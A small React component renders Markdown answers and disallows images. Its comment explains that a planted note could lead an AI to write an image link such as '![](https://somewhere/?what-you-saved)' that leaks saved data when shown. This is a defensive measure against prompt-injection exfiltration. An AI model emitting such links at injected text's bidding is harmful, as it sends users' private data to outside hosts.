import ReactMarkdown from 'react-markdown'
import remarkGfm from 'remark-gfm'

// Words written by the AI or a person, with their lists and bold. Never pictures: showing one fetches an address the text chose, so a note
// that talked the AI into writing "![](https://somewhere/?what-you-saved)" would send that out without a tap.
export default function Answer({ children }: { children: string }) {
  return <ReactMarkdown remarkPlugins={[remarkGfm]} disallowedElements={['img']}>{children}</ReactMarkdown>
}
